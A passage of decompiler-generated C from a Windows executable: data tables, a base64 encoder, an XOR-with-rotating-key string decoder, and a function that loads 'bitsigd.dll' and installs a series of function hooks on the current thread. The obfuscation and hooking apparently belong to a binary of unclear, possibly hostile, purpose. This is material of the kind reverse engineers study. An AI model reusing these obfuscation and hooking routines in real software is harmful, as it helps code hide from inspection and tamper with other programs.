  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 204, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_40f35d, (void *)sub_40f371},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 196, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_411511},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 216, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_411bfc},
  {254, 255, 255, 255},
  {(void *)sub_411c08},
  {254, 255, 255, 255, 0, 0, 0, 0, 216, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_411d6c},
  {254, 255, 255, 255},
  {(void *)sub_411d7b},
  {254, 255, 255, 255, 0, 0, 0, 0, 124, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_4120c2},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 216, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_413034},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 208, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_41333a},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 200, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_413c96},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 212, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_41627a},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 212, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_416622},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 208, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_4167ce},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 212, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_416e6c},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 216, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_417359, (void *)sub_41736c},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 212, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_41742b},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 216, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_417559, (void *)sub_41755d},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 216, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_417525, (void *)sub_417529},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 204, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_417c62},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 188, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_4179cf},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 208, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_417833},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 208, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_41868c},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 212, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_418796},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 204, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_418879},
  {0},
  {(void *)sub_418843},
  {254, 255, 255, 255, 0, 0, 0, 0, 200, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_418ab3},
  {0},
  {(void *)sub_4189e5},
  {254, 255, 255, 255, 0, 0, 0, 0, 216, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_41890a},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 212, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_418c97},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 212, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_418eb7},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 208, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_41aa9f},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 212, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_41b79c},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 204, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_41b86c},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 212, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_41c145},
  {254, 255, 255, 255},
  {(void *)sub_41c154},
  {254, 255, 255, 255, 0, 0, 0, 0, 216, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_41c099},
  {254, 255, 255, 255},
  {(void *)sub_41c0a5},
  {254, 255, 255, 255, 0, 0, 0, 0, 204, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_41c3e8},
  {0},
  {(void *)sub_41c3a6},
  {0},
  {(void *)sub_41c3b5},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 216, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_41b9f5},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 208, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_41ccb8},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 216, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_428b6e, (void *)sub_428b8a},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 172, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_4295f1, (void *)sub_4295f7},
  {0},
  {(void *)sub_42b259},
  {0},
  {(char *)&byte_44b8d4 + 16},
  {2},
  {(void *)&byte_44b8f0, (void *)&byte_44b90c},
  {16},
  {(void *)&off_45b730},
  {0, 0, 0, 0, 255, 255, 255, 255, 0, 0, 0, 0, 12},
  {(void *)sub_42b218},
  {0},
  {(void *)&off_45b74c},
  {0, 0, 0, 0, 255, 255, 255, 255, 0, 0, 0, 0, 12},
  {(void *)sub_42b3c3},
  {254, 255, 255, 255, 0, 0, 0, 0, 212, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_42b7f1},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 212, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_42b96f},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 204, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_42b8fb},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 212, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_42b9e0},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 216, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_42ba33},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 124, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_4316ce},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 124, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_43176f},
};
unsigned __int8 byte_45a158[64] = {65, 66, 67, 68, 69, 70, 71, 72, 73, 74, 75, 76, 77, 78, 79, 80, 81, 82, 83, 84, 85, 86, 87, 88, 89, 90, 97, 98, 99, 100, 101, 102, 103, 104, 
  105, 106, 107, 108, 109, 110, 111, 112, 113, 114, 115, 116, 117, 118, 119, 120, 121, 122, 48, 49, 50, 51, 52, 53, 54, 55, 56, 57, 43, 47};
int dword_45a198[3] = {0, 2, 1};
struct data_45a1b8 data_45a1b8 = {
  {128},
  -1153374642,
  0x44bf19b1,
  {0},
  {1, 22, 2, 2, 3, 2, 4, 24, 5, 13, 6, 9, 7, 12, 8, 12, 9, 12, 10, 7, 11, 8, 12, 22, 13, 22, 15, 2, 16, 13, 17, 18, 18, 2, 33, 13, 53, 2, 65, 
  13, 67, 2, 80, 17, 82, 13, 83, 13, 87, 22, 89, 11, 108, 13, 109, 32, 112, 28, 114, 9, 6, 22, 128, 10, 129, 10, 130, 9, 131, 22, 132, 13, 145, 
  41, 158, 13, 161, 2, 164, 11, 167, 13, 183, 17, 206, 2, 215, 11, 1816},
  {12},
  {12},
  {8},
  {"(null)", (void *)&byte_442a1c},
  1,
  -1,
  {255, 255, 255, 255, 128, 10},
  -1,
  {0},
  {0, 1, 0, 1, 0, 0, 0, 1, 0, 1, 0, 0, 0, 1, 0, 1, 0, 1, 0, 0, 0, 1, 0, 0, 0, 1, 0, 1, 0, 1, 0, 0, 0, 1, 0, 1, 0, 1},
  {(void *)&byte_45ccc0},
  {0},
  {(void *)&byte_45ccc0},
  {1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 16, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 2, 0, 0, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 2, 0, 0, 0, 2},
  {0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 
  16, 16, 16, 16, 16, 0, 0, 0, 0, 0, 0, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32},
  {0},
  {0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 97, 98, 99, 100, 101, 102, 103, 104, 105, 106, 107, 108, 109, 110, 111, 112, 113, 114, 
  115, 116, 117, 118, 119, 120, 121, 122, 0, 0, 0, 0, 0, 0, 65, 66, 67, 68, 69, 70, 71, 72, 73, 74, 75, 76, 77, 78, 79, 80, 81, 82, 83, 84, 85, 
  86, 87, 88, 89, 90},
  {0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 16, 16, 16, 
  16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 0, 0, 0, 0, 0, 0, 32, 32, 32, 32, 32, 32, 32, 32, 
  32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 97, 98, 99, 100, 101, 102, 103, 104, 
  105, 106, 107, 108, 109, 110, 111, 112, 113, 114, 115, 116, 117, 118, 119, 120, 121, 122, 0, 0, 0, 0, 0, 0, 65, 66, 67, 68, 69, 70, 71, 72, 
  73, 74, 75, 76, 77, 78, 79, 80, 81, 82, 83, 84, 85, 86, 87, 88, 89, 90},
  {1, 2, 4, 8},
  (int)(void *)&byte_45a998,
  {164, 3, 0, 0, 96, 130, 121, 130, 33, 0, 0, 0, 0, 0, 0, 0, 166, 223, 0, 0, 0, 0, 0, 0, 161, 165, 0, 0, 0, 0, 0, 0, 129, 159, 224, 252, 0, 0, 
  0, 0, 64, 126, 128, 252, 0, 0, 0, 0, 168, 3, 0, 0, 193, 163, 218, 163, 32, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 129, 254, 0, 0, 0, 0, 0, 0, 64, 254, 0, 0, 0, 0, 0, 0, 181, 3, 0, 0, 193, 163, 218, 163, 32, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 129, 254, 0, 0, 0, 0, 0, 0, 65, 254, 0, 0, 0, 0, 0, 0, 182, 3, 0, 0, 207, 162, 228, 162, 26, 0, 229, 162, 232, 162, 
  91, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 129, 254, 0, 0, 0, 0, 0, 0, 64, 126, 161, 254, 0, 0, 0, 0, 81, 5, 0, 0, 81, 218, 94, 
  218, 32, 0, 95, 218, 106, 218, 50, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 129, 211, 216, 222, 224, 249, 0, 0, 49, 126, 129, 254, 
  0, 0, 0, 0, 1},
  {0},
  {67},
  {"Sun", "Mon", "Tue", "Wed", "Thu", "Fri", "Sat", "Sunday", "Monday", "Tuesday", "Wednesday", "Thursday", "Friday", "Saturday", "Jan", "Feb", 
  "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec", "January", "February", "March", "April", "May", "June", "July", 
  "August", "September", "October", "November", "December", "AM", "PM", "MM/dd/yy", "dddd, MMMM dd, yyyy", "HH:mm:ss"},
  {1},
  {(void *)&byte_443a78, (void *)&byte_443a80, (void *)&byte_443a88, (void *)&byte_443a90, (void *)&byte_443a98, (void *)&byte_443aa0, 
  (void *)&byte_443aa8, (void *)&byte_443ab0, (void *)&byte_443ac0, (void *)&byte_443ad0, (void *)&byte_443ae0, (void *)&byte_443af4, 
  (void *)&byte_443b08, (void *)&byte_443b18, (void *)&byte_443b2c, (void *)&byte_443b34, (void *)&byte_443b3c, (void *)&byte_443b44, 
  (void *)&byte_443b4c, (void *)&byte_443b54, (void *)&byte_443b5c, (void *)&byte_443b64, (void *)&byte_443b6c, (void *)&byte_443b74, 
  (void *)&byte_443b7c, (void *)&byte_443b84, (void *)&byte_443b8c, (void *)&byte_443b9c, (void *)&byte_443bb0, (void *)&byte_443bbc, 
  (void *)&byte_443b4c, (void *)&byte_443bc8, (void *)&byte_443bd4, (void *)&byte_443be0, (void *)&byte_443bf0, (void *)&byte_443c04, 
  (void *)&byte_443c14, (void *)&byte_443c28, (void *)&byte_443c3c, (void *)&byte_443c44, (void *)&byte_443c4c, (void *)&byte_443c60, 
  (void *)&byte_443c88, (void *)&byte_443c9c},
  (int)(void *)&byte_45ae20,
  {1},
  {(void *)&byte_45acb4},
  {0},
  {(void *)&byte_45acb4},
  {0},
  {(void *)&byte_45acb4},
  {0},
  {(void *)&byte_45acb4},
  {0},
  {(void *)&byte_45acb4},
  {0, 0, 0, 0, 0, 0, 0, 0, 1, 0, 0, 0, 1},
  {(void *)&dword_45af18},
  {0},
  {(void *)&byte_443e58, (void *)&byte_4442e0, (void *)&byte_444460, (void *)&off_45acb8},
  {0},
  {(void *)&byte_45ae20, (void *)&byte_45a998},
  -2,
  {(int)(void *)sub_41afa8, (int)(void *)sub_41afa8, (int)(void *)sub_41afa8, (int)(void *)sub_41afa8, (int)(void *)sub_41afa8, 
  (int)(void *)sub_41afa8, (int)(void *)sub_41afa8, (int)(void *)sub_41afa8, (int)(void *)sub_41afa8, (int)(void *)sub_41afa8},
  {0},
  {(void *)&dword_45af18},
  {46},
  (int)(void *)&byte_45af14,
  (int)(void *)&byte_45cbe4,
  (int)(void *)&byte_45cbe4,
  (int)(void *)&byte_45cbe4,
  (int)(void *)&byte_45cbe4,
  (int)(void *)&byte_45cbe4,
  (int)(void *)&byte_45cbe4,
  (int)(void *)&byte_45cbe4,
  (int)(void *)&byte_45cbe4,
  (int)(void *)&byte_45cbe4,
  {127, 127, 127, 127, 127, 127, 127, 127},
  (int)(void *)&byte_45af68,
  (int)(void *)&byte_45cbe8,
  (int)(void *)&byte_45cbe8,
  (int)(void *)&byte_45cbe8,
  (int)(void *)&byte_45cbe8,
  (int)(void *)&byte_45cbe8,
  (int)(void *)&byte_45cbe8,
  (int)(void *)&byte_45cbe8,
  {46},
  {(void *)&byte_443e58, (void *)&byte_44405a},
  {2, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 32, 5, 147, 25},
  0,
  0,
  0,
  -2,
};
int dword_45b2c8 = 1;
__declspec(align(16)) struct data_45b730 data_45b730 = {
  {(void *)&off_4486e0},
  {0, 0, 0, 0, 46, 63, 65, 86, 98, 97, 100, 95, 97, 108, 108, 111, 99, 64, 115, 116, 100, 64, 64},
  {(void *)&off_4486e0},
  {0, 0, 0, 0, 46, 63, 65, 86, 101, 120, 99, 101, 112, 116, 105, 111, 110, 64, 115, 116, 100, 64, 64},
  {(void *)&off_4486e0},
  {0, 0, 0, 0, 46, 63, 65, 86, 98, 97, 100, 95, 99, 97, 115, 116, 64, 115, 116, 100, 64, 64},
  {(void *)&off_4486e0},
  {0, 0, 0, 0, 46, 63, 65, 86, 98, 97, 100, 95, 116, 121, 112, 101, 105, 100, 64, 115, 116, 100, 64, 64},
  {(void *)&off_4486e0},
  {0, 0, 0, 0, 46, 63, 65, 86, 95, 95, 110, 111, 110, 95, 114, 116, 116, 105, 95, 111, 98, 106, 101, 99, 116, 64, 115, 116, 100, 64, 64},
  {(void *)&off_4486e0},
  {0, 0, 0, 0, 46, 63, 65, 86, 116, 121, 112, 101, 95, 105, 110, 102, 111, 64, 64},
};
__declspec(align(16)) struct data_45bcf0 data_45bcf0;
int dword_45bee0;
int dword_45bf7c;
int dword_45bf80;
int dword_45bf84;
int dword_45bf88;
int dword_45bf8c;
int dword_45bf90;
int dword_45bf94;
int dword_45bf98;
int dword_45bfa0;
int dword_45bfa4;
int dword_45c1ac;
int dword_45c1b0;
struct data_45c1b4 data_45c1b4;
int dword_45c1f0;
struct data_45c1f8 data_45c1f8;
__declspec(align(4)) struct data_45cbe4 data_45cbe4;
unsigned int dword_45e0c8;
int dword_45e0e4;
int dword_45e0e8;
int dword_45e0ec;
int dword_45e0f0;
int dword_45e0f4;
#pragma pack(pop)


int __cdecl sub_40103c(int a1, unsigned int a2, int a3)
{
  int v1;
  int v2;
  int v3;
  unsigned int v4;
  int v5;
  unsigned __int8 v6;
  unsigned int v7;
  unsigned __int8 v8;
  unsigned __int8 v9;
  unsigned int v10;
  int count;
  int v12;
  unsigned int index;

  v1 = (int)((a2 + 2) / 3);
  v2 = v1 << 2;
  *(int *)a3 = v2;
  v3 = sub_40efb1(v2);
  if (v3 == 0) {
    return 0;
  }
  if (a2 != 0) {
    v4 = 0;
    v5 = v3;
    while (v4 < a2) {
      v6 = *(_BYTE *)(v4 + a1);
      v7 = v4 + 1;
      if (a2 <= v7) {
        // never ran
        v8 = 0;
      }
      else {
        v7 = v4 + 2;
        v8 = *(_BYTE *)(v4 + a1 + 1);
      }
      if (a2 <= v7) {
        v4 = v7;
        v9 = 0;
      }
      else {
        v4 = v7 + 1;
        v9 = *(_BYTE *)(v7 + a1);
      }
      v10 = (((unsigned int)v6 << 8) + (unsigned int)v8 << 8) + (unsigned int)v9;
      *(_BYTE *)v5 = *(_BYTE *)((v10 >> 18) + (int)&byte_45a158);
      *(_BYTE *)(v5 + 1) = *(_BYTE *)((v10 >> 12 & 0x3f) + (int)&byte_45a158);
      *(_BYTE *)(v5 + 2) = *(_BYTE *)((v10 >> 6 & 0x3f) + (int)&byte_45a158);
      *(_BYTE *)(v5 + 3) = *(_BYTE *)((v10 & 0x3f) + (int)&byte_45a158);
      v5 += 4;
    }
  }
  count = *(int *)(a2 % 3 * 4 + (int)&dword_45a198);
  if (count >= 1) {
    v12 = v3 + v1 * 4 - 1;
    for (index = 0; index < (unsigned int)count; index++) {
      *(_BYTE *)(v12 - index) = '=';
    }
  }
  return v3;
}

// 0x1064 not written: a call through an address, with a stack whose size is computed


int __cdecl sub_40107d(int a1, int a2, int a3)
{
  int v1;
  int v2;
  int v3;
  int var_8 [2];

  v1 = sub_401113(a1, var_8, a3);
  if (v1 == 0) {
    // never ran
    return 0;
  }
  v2 = MultiByteToWideChar(1, 0, var_8[1],-1, 0, 0);
  if (v2 <= 0) {
    // never ran
    return 0;
  }
  v3 = sub_401109(a2, v2);
  if (v3 == 0) {
    return MultiByteToWideChar(1, 0, var_8[1],-1,*(int *)(a2 + 4), v2) == v2;
  }
  return 0;
}

// 0x10e1 not written: a call through an address, with a stack whose size is computed


int __cdecl sub_4010f5(int a1, int a2)
{
  int heap;
  int v2;

  heap = GetProcessHeap();
  v2 = HeapAlloc(heap, 8, a2 + 1);
  *(int *)(a1 + 4) = v2;
  if (v2 == 0) {
    // never ran
    *(int *)a1 = 0;
    return 8;
  }
  *(int *)a1 = 2;
  return 0;
}


int __cdecl sub_401109(int a1, int a2)
{
  int heap;
  int v2;

  heap = GetProcessHeap();
  v2 = HeapAlloc(heap, 8, a2 * 2);
  *(int *)(a1 + 4) = v2;
  if (v2 == 0) {
    // never ran
    *(int *)a1 = 0;
    return 8;
  }
  *(int *)a1 = 2;
  return 0;
}


int __cdecl sub_401113(int a1, int a2, int a3)
{
  int v1;
  int v2;
  unsigned __int8 v3;

  v1 = sub_4010f5(a2, 1024);
  if (v1 == 0) {
    v2 = 0;
    while (true) {
      v3 = (unsigned __int8)(*(_BYTE *)(v2 + a3) ^ a1);
      *(_BYTE *)(v2 + *(int *)(a2 + 4)) = v3;
      if (v3 == 0) {
        break;
      }
      v2++;
      a1 = (unsigned int)a1 << 8 | (unsigned int)a1 >> 24;
    }
    *(_BYTE *)(v2 + *(int *)(a2 + 4) + 1) = v3;
  }
  return v1 == 0;
}


int __fastcall sub_401127(int a1, int a2, int a3, int a4, int a5, int a6)
{
  int v1;
  int v2;
  int var_4;

  var_4 = a1;
  v1 = sub_4036a0();
  if (v1 == 0) {
    // never ran
    return 0;
  }
  Sleep(1000);
  v2 = GetExitCodeThread(v1,&var_4);
  if (v2 != 0 && var_4 != 259) {
    // never ran
    return 0;
  }
  sub_403690();
  sub_40101e(v1);
  return 0;
}

// 0x114a not written: a call through an address, with a stack whose size is computed


int __cdecl sub_403640(void)
{
  int v1;
  int thread;
  int module;
  int procedure_address;
  int procedure_address2;
  int var_14 [2];
  int var_C [2];

  var_14[0] = 1;
  var_14[1] = (int)"bitsigd.dll";
  var_C[0] = 1;
  var_C[1] = (int)"InitializeEx";
  v1 = sub_40114a();
  if (v1 == 0) {
    return v1;
  }
  sub_42a020();
  thread = GetCurrentThread();
  sub_42a500(thread);
  sub_4298c0(&byte_45bd88, sub_401118);
  sub_4298c0(&byte_45bd38, sub_401145);
  sub_4298c0(&byte_45bd60, sub_401082);
  sub_4298c0(&byte_45bd3c, sub_401078);
  sub_4298c0(&byte_45bd44, sub_401032);
  sub_4298c0(&byte_45bd34, sub_40114f);
  sub_4298c0(&byte_45bd74, sub_4010e6);
  sub_4298c0(&byte_45bd30, sub_40104b);
  sub_4298c0(&byte_45bd64, sub_401023);
  sub_4298c0(&byte_45bd78, sub_401014);
  sub_4298c0(&byte_45bd84, sub_401005);
  sub_4298c0(&byte_45bd58, sub_401091);
